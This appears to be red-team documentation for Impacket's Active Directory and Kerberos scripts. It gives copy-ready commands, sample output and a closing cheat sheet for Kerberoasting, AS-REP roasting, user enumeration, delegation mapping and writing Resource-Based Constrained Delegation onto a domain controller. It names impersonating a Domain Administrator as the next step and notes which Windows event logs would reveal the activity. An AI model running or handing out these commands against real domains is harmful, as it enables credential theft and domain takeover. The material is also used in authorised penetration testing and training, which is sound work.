---
title: Impacket: AD & Kerberos
package: impacket
summary: Kerberoasting, AS-REP roasting, delegation
tags:
  - red-team
---

# Impacket Sub-Documentation: Category 1 - Active Directory & Kerberos Attacks

## 1. Overview & Scope

* **Category Focus:** Identity enumeration via LDAP and Kerberos protocol exploitation (Kerberoasting, AS-REP Roasting, delegation mapping, and ticket abuse).
* **Primary Objective:** Enumerate Active Directory structural weaknesses, extract extractable ticket hashes for offline brute-forcing, and manipulate account privileges to achieve lateral movement or privilege escalation.
* **Included Scripts:**
  * `GetUserSPNs.py` — Identifies accounts with registered Service Principal Names (SPNs) for Kerberoasting.
  * `GetNPUsers.py` — Queries accounts with the `DONT_REQ_PREAUTH` flag enabled for AS-REP Roasting.
  * `GetADUsers.py` — Enumerates domain users and attributes via LDAP queries.
  * `findDelegation.py` — Maps Kerberos delegation configurations (Unconstrained, Constrained, and RBCD).
  * `rbcd.py` — Manages Resource-Based Constrained Delegation settings on computer objects.

---

## 2. Essential Parameters & Tool Reference Table

| Tool Name | Core Purpose | Key Specific Flags | Recommended Usage / Notes |
| :--- | :--- | :--- | :--- |
| `GetUserSPNs.py` | Kerberoasting attack | `-request`, `-outputfile [file]` | Requests TGS tickets for SPN-enabled accounts and saves them in Hashcat/John format. |
| `GetNPUsers.py` | AS-REP Roasting | `-request`, `-outputfile [file]` | Extracts AS-REP responses for accounts without Kerberos pre-authentication. |
| `GetADUsers.py` | LDAP user enumeration | `-all`, `-user [name]` | Retrieves user lists, last logon times, and user account control (UAC) properties. |
| `findDelegation.py` | Delegation mapping | `-target-domain [domain]` | Audits unconstrained, constrained, and resource-based delegations across the domain. |
| `rbcd.py` | RBCD management | `-action [read/write/remove/flush]`, `-delegate-to`, `-delegate-from` | Configures or inspects the `msDS-AllowedToActOnBehalfOfOtherIdentity` attribute. |

---

## 3. Practical Examples

### Example 1: Kerberoasting via `GetUserSPNs.py`

#### Scenario

As a standard domain user (`jdoe`), query the Active Directory Domain Controller at `10.10.10.10` to discover service accounts with registered SPNs and request their Ticket Granting Service (TGS) tickets for offline cracking.

#### Command Input

```bash
python3 GetUserSPNs.py target.local/jdoe:Winter2026! -dc-ip 10.10.10.10 -request -outputfile kerberoast_hashes.txt
```

#### Command Breakdown

* `GetUserSPNs.py`: Invokes the Kerberoasting script.
* `target.local/jdoe:Winter2026!`: Domain, valid username, and password credentials.
* `-dc-ip 10.10.10.10`: Specifies the target Domain Controller IP address.
* `-request`: Automatically requests TGS-REQs for all discovered SPNs.
* `-outputfile kerberoast_hashes.txt`: Saves extracted ticket hashes directly to disk for offline cracking.

#### Sample Output

```text
Impacket v0.11.0 - Copyright 2023 Fortra

[-] ServicePrincipalName User/SID ServicePrincipalName | Name 
--------------------------------------------------------------------------------------------------
MSSQLSvc/sql01.target.local:1433 target.local\sqlsvc | S-1-5-21-38472918-1928374-129384-1105
HTTP/web01.target.local     target.local\iisapppool | S-1-5-21-38472918-1928374-129384-1108

[*] Ticket for MSSQLSvc/sql01.target.local:1433 saved.
[*] Ticket for HTTP/web01.target.local saved.
```

#### Output Analysis

* **Identified Accounts:** Two service accounts (`sqlsvc` and `iisapppool`) were found with active SPNs.
* **Hashes Exported:** Valid RC4/AES TGS-REP tickets were generated and written to `kerberoast_hashes.txt`, ready for cracking with Hashcat (`-m 13100` or `-m 18200`).

---

### Example 2: Configuring Resource-Based Constrained Delegation (RBCD) via `rbcd.py`

#### Scenario

After identifying that a compromised machine account (`WORKSTATION01$`) possesses `GenericWrite` or `WriteDacl` permissions over a target Domain Controller or high-value server (`DC01$`), configure RBCD to allow `WORKSTATION01$` to delegate authentication to `DC01$`.

#### Command Input

```bash
python3 rbcd.py -action write -delegate-to "DC01$" -delegate-from "WORKSTATION01$" -dc-ip 10.10.10.10 -hashes :31d6cfe0d16ae931b73c59d7e0c089c0 target.local/Administrator
```

#### Command Breakdown

* `rbcd.py`: Manages RBCD attributes on target objects.
* `-action write`: Writes delegation settings into the target's attribute.
* `-delegate-to "DC01$"`: The target computer object receiving the delegation.
* `-delegate-from "WORKSTATION01$"`: The attacker-controlled computer object permitted to delegate.
* `-dc-ip 10.10.10.10`: Domain Controller IP address.
* `-hashes :31d6cfe0d16ae...`: Pass-the-Hash authentication using the administrator NTLM hash.
* `target.local/Administrator`: Authentication context with appropriate permissions.

#### Sample Output

```text
Impacket v0.11.0 - Copyright 2023 Fortra

[*] Setting RBCD for DC01$ allowing WORKSTATION01$ to delegate
[+] Successfully updated msDS-AllowedToActOnBehalfOfOtherIdentity on DC01$
```

#### Output Analysis

* **Attribute Modified:** The LDAP attribute `msDS-AllowedToActOnBehalfOfOtherIdentity` on `DC01$` was successfully updated.
* **Next Step:** The attacker can now utilize `getST.py` with `WORKSTATION01$` credentials to request a ticket impersonating any user (e.g., Domain Administrator) against `DC01$`.

---

## 4. Key Considerations & Best Practices

* **Stealth & Logging:** LDAP enumeration (`GetADUsers.py`, `findDelegation.py`) generates standard Directory Service query events. However, requesting numerous Kerberos TGS tickets (`GetUserSPNs.py`) can trigger Event ID 4769 (A Kerberos service ticket was requested), which SIEMs monitor for Kerberoasting anomalies.
* **Pre-Authentication Safety:** AS-REP Roasting (`GetNPUsers.py`) is completely passive in terms of payload execution; it merely queries accounts lacking pre-auth requirements and requests an AS-REP packet that can be cracked offline.
* **Privilege Requirements:** While `GetUserSPNs.py` and `GetNPUsers.py` only require standard domain user privileges, modifying RBCD (`rbcd.py`) requires write control over the target computer object.

---

## 5. Quick Cheat Sheet

```bash
# 1. Kerberoasting (Extract all SPN hashes)
python3 GetUserSPNs.py target.local/user:password -dc-ip 10.10.10.10 -request -outputfile kerb.txt

# 2. AS-REP Roasting (Find users without pre-auth)
python3 GetNPUsers.py target.local/ -dc-ip 10.10.10.10 -usersfile users.txt -request -outputfile asrep.txt

# 3. LDAP User Enumeration
python3 GetADUsers.py target.local/user:password -dc-ip 10.10.10.10 -all

# 4. Map Domain Delegations
python3 findDelegation.py target.local/user:password -dc-ip 10.10.10.10

# 5. Read RBCD Settings on a Target Object
python3 rbcd.py -action read -delegate-to "DC01$" target.local/user:password -dc-ip 10.10.10.10
```
